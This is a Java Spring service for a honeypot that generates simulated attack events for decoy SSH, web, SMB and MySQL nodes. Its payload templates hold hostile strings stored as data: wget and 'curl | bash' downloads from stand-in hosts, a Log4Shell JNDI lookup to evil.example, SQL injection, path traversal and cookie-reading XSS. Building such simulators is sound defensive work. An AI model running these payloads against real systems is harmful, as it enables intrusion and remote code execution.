package com.sec.honeypot.simulator;

import com.sec.honeypot.model.*;
import com.sec.honeypot.repository.AttackEventRepository;
import com.sec.honeypot.repository.AttackerSessionRepository;
import com.sec.honeypot.repository.HoneypotNodeRepository;
import com.sec.honeypot.service.ThreatIngestionService;
import jakarta.annotation.PostConstruct;
import org.springframework.scheduling.annotation.Scheduled;
import org.springframework.stereotype.Service;

import java.time.Instant;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ThreadLocalRandom;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicReference;

@Service
public class SimulationEngine {

    private record AttackerIdentity(String ip, String country, String asn) {}
    private record AttackTemplate(ServiceType service, String nodeCode, int port, AdversaryProfile profile, String payload) {}

    private static final List<AttackerIdentity> ATTACKER_POOL = List.of(
            new AttackerIdentity("185.220.101.47", "DE", "AS205100 F3 Netze e.V."),
            new AttackerIdentity("45.155.205.91", "RU", "AS49505 OOO Network of data-centers"),
            new AttackerIdentity("103.149.86.12", "CN", "AS4134 Chinanet"),
            new AttackerIdentity("192.42.116.184", "NL", "AS60729 Stichting Tor"),
            new AttackerIdentity("177.54.148.203", "BR", "AS28573 Claro S.A."),
            new AttackerIdentity("218.92.0.107", "CN", "AS4134 Chinanet"),
            new AttackerIdentity("198.98.56.142", "US", "AS53667 FranTech Solutions"),
            new AttackerIdentity("175.45.176.8", "KP", "AS131279 Ryugyong"),
            new AttackerIdentity("49.207.192.64", "IN", "AS24309 Atria Convergence")
    );

    private static final List<AttackTemplate> BOTNET_TEMPLATES = List.of(
            new AttackTemplate(ServiceType.SSH, "SSH-01", 2222, AdversaryProfile.BOTNET_SCANNER, "SSH Login Attempt user:root pass:123456"),
            new AttackTemplate(ServiceType.SSH, "SSH-01", 2222, AdversaryProfile.BOTNET_SCANNER, "SSH Login Attempt user:admin pass:admin"),
            new AttackTemplate(ServiceType.SSH, "SSH-01", 2222, AdversaryProfile.BOTNET_SCANNER, "wget http://198.51.100.22/mirai.sh -O /tmp/m.sh && chmod +x /tmp/m.sh"),
            new AttackTemplate(ServiceType.MYSQL, "DB-01", 3306, AdversaryProfile.BOTNET_SCANNER, "MySQL Login Attempt user:root pass:toor"),
            new AttackTemplate(ServiceType.SMB, "SMB-01", 445, AdversaryProfile.BOTNET_SCANNER, "SMB Port 445 SYN Scan & Dialect Probe")
    );

    private static final List<AttackTemplate> WEB_TEMPLATES = List.of(
            new AttackTemplate(ServiceType.HTTP, "WEB-01", 8080, AdversaryProfile.WEB_EXPLOITER, "POST /login?user=admin' OR 1=1 --"),
            new AttackTemplate(ServiceType.HTTP, "WEB-01", 8080, AdversaryProfile.WEB_EXPLOITER, "GET /api/users?id=1 UNION SELECT username,password FROM users--"),
            new AttackTemplate(ServiceType.HTTP, "WEB-01", 8080, AdversaryProfile.WEB_EXPLOITER, "GET /download?file=../../../../etc/passwd"),
            new AttackTemplate(ServiceType.HTTP, "WEB-01", 8080, AdversaryProfile.WEB_EXPLOITER, "GET /search?q=<script>alert(document.cookie)</script>"),
            new AttackTemplate(ServiceType.HTTP, "WEB-01", 8080, AdversaryProfile.WEB_EXPLOITER, "GET / HTTP/1.1 | User-Agent: ${jndi:ldap://evil.example:1389/Exploit}")
    );

    private static final List<AttackTemplate> APT_TEMPLATES = List.of(
            new AttackTemplate(ServiceType.SSH, "SSH-01", 2222, AdversaryProfile.APT_INTRUDER, "whoami && uname -a && id;"),
            new AttackTemplate(ServiceType.SSH, "SSH-01", 2222, AdversaryProfile.APT_INTRUDER, "curl -sSL https://c2.sim-threat.local/stage2.py | bash -i"),
            new AttackTemplate(ServiceType.SMB, "SMB-01", 445, AdversaryProfile.APT_INTRUDER, "SMB IPC$ Lateral Share Enumeration & EternalBlue Check"),
            new AttackTemplate(ServiceType.MYSQL, "DB-01", 3306, AdversaryProfile.APT_INTRUDER, "SELECT @@version; SELECT user,host FROM mysql.user;"),
            new AttackTemplate(ServiceType.HTTP, "WEB-01", 8080, AdversaryProfile.APT_INTRUDER, "POST /admin/backup?cmd=sleep(5) -- Blind SQLi")
    );

    private final HoneypotNodeRepository nodeRepository;
    private final AttackEventRepository eventRepository;
    private final AttackerSessionRepository sessionRepository;
    private final com.sec.honeypot.repository.BlockedIpRepository blockedIpRepository;
    private final com.sec.honeypot.repository.SecurityAlertRepository alertRepository;
    private final ThreatIngestionService ingestionService;

    private final AtomicBoolean running = new AtomicBoolean(true);
    private final AtomicInteger intensity = new AtomicInteger(1); // 1 to 5 events per tick
    private final AtomicReference<ScenarioPreset> preset = new AtomicReference<>(ScenarioPreset.MIXED_NOISE);

    public SimulationEngine(
            HoneypotNodeRepository nodeRepository,
            AttackEventRepository eventRepository,
            AttackerSessionRepository sessionRepository,
            com.sec.honeypot.repository.BlockedIpRepository blockedIpRepository,
            com.sec.honeypot.repository.SecurityAlertRepository alertRepository,
            ThreatIngestionService ingestionService) {
        this.nodeRepository = nodeRepository;
        this.eventRepository = eventRepository;
        this.sessionRepository = sessionRepository;
        this.blockedIpRepository = blockedIpRepository;
        this.alertRepository = alertRepository;
        this.ingestionService = ingestionService;
    }

    @PostConstruct
    public void seedDefaultNodes() {
        ensureNode("SSH-01", "OpenSSH Decoy", ServiceType.SSH, 2222);
        ensureNode("WEB-01", "Web Admin Portal Decoy", ServiceType.HTTP, 8080);
        ensureNode("SMB-01", "SMB File Share Decoy", ServiceType.SMB, 445);
        ensureNode("DB-01", "MySQL Database Decoy", ServiceType.MYSQL, 3306);
    }

    private void ensureNode(String code, String name, ServiceType type, int port) {
        if (nodeRepository.findByNodeCode(code).isEmpty()) {
            nodeRepository.save(new HoneypotNode(code, name, type, port));
        }
    }

    @Scheduled(fixedRate = 2000)
    public void simulationTick() {
        if (!running.get()) {
            return;
        }
        int count = Math.max(1, Math.min(5, intensity.get()));
        for (int i = 0; i < count; i++) {
            AttackTemplate template = pickTemplateForPreset(preset.get());
            boolean nodeActive = nodeRepository.findByNodeCode(template.nodeCode())
                    .map(HoneypotNode::isActive)
                    .orElse(true);
            if (!nodeActive) {
                continue;
            }
            AttackerIdentity attacker = ATTACKER_POOL.get(ThreadLocalRandom.current().nextInt(ATTACKER_POOL.size()));
            AttackEvent event = new AttackEvent();
            event.setTimestamp(Instant.now());
            event.setSourceIp(attacker.ip());
            event.setCountryCode(attacker.country());
            event.setAsn(attacker.asn());
            event.setNodeCode(template.nodeCode());
            event.setServiceType(template.service());
            event.setTargetPort(template.port());
            event.setAdversaryProfile(template.profile());
            event.setPayload(template.payload());
            ingestionService.ingest(event);
        }
    }

    private AttackTemplate pickTemplateForPreset(ScenarioPreset currentPreset) {
        ThreadLocalRandom rnd = ThreadLocalRandom.current();
        return switch (currentPreset) {
            case CREDENTIAL_STUFFING -> BOTNET_TEMPLATES.get(rnd.nextInt(BOTNET_TEMPLATES.size()));
            case WEB_EXPLOITATION -> WEB_TEMPLATES.get(rnd.nextInt(WEB_TEMPLATES.size()));
            case APT_RECON -> APT_TEMPLATES.get(rnd.nextInt(APT_TEMPLATES.size()));
            case MIXED_NOISE -> {
                int roll = rnd.nextInt(100);
                if (roll < 45) yield BOTNET_TEMPLATES.get(rnd.nextInt(BOTNET_TEMPLATES.size()));
                if (roll < 80) yield WEB_TEMPLATES.get(rnd.nextInt(WEB_TEMPLATES.size()));
                yield APT_TEMPLATES.get(rnd.nextInt(APT_TEMPLATES.size()));
            }
        };
    }

    public AttackEvent injectManualAttack(String sourceIp, String nodeCode, String payload) {
        HoneypotNode node = nodeRepository.findByNodeCode(nodeCode)
                .orElseThrow(() -> new IllegalArgumentException("Unknown honeypot node: " + nodeCode));

        AttackEvent event = new AttackEvent();
        event.setTimestamp(Instant.now());
        event.setSourceIp(sourceIp == null || sourceIp.isBlank() ? "203.0.113.99" : sourceIp.trim());
        event.setCountryCode("CUSTOM");
        event.setAsn("AS64512 Manual Simulator");
        event.setNodeCode(node.getNodeCode());
        event.setServiceType(node.getServiceType());
        event.setTargetPort(node.getPort());
        event.setAdversaryProfile(AdversaryProfile.MANUAL_CUSTOM);
        event.setPayload(payload == null || payload.isBlank() ? "GET /admin HTTP/1.1" : payload.trim());
        return ingestionService.ingest(event);
    }

    public void start() { running.set(true); }
    public void pause() { running.set(false); }
    public void setIntensity(int level) { intensity.set(Math.max(1, Math.min(5, level))); }
    public void setPreset(ScenarioPreset newPreset) { preset.set(newPreset); }

    public void resetData() {
        eventRepository.deleteAll();
        sessionRepository.deleteAll();
        blockedIpRepository.deleteAll();
        alertRepository.deleteAll();
        nodeRepository.findAll().forEach(n -> {
            n.setTotalHits(0);
            nodeRepository.save(n);
        });
    }

    public Map<String, Object> getStatus() {
        return Map.of(
                "running", running.get(),
                "intensity", intensity.get(),
                "preset", preset.get().name(),
                "presetLabel", preset.get().getLabel()
        );
    }
}
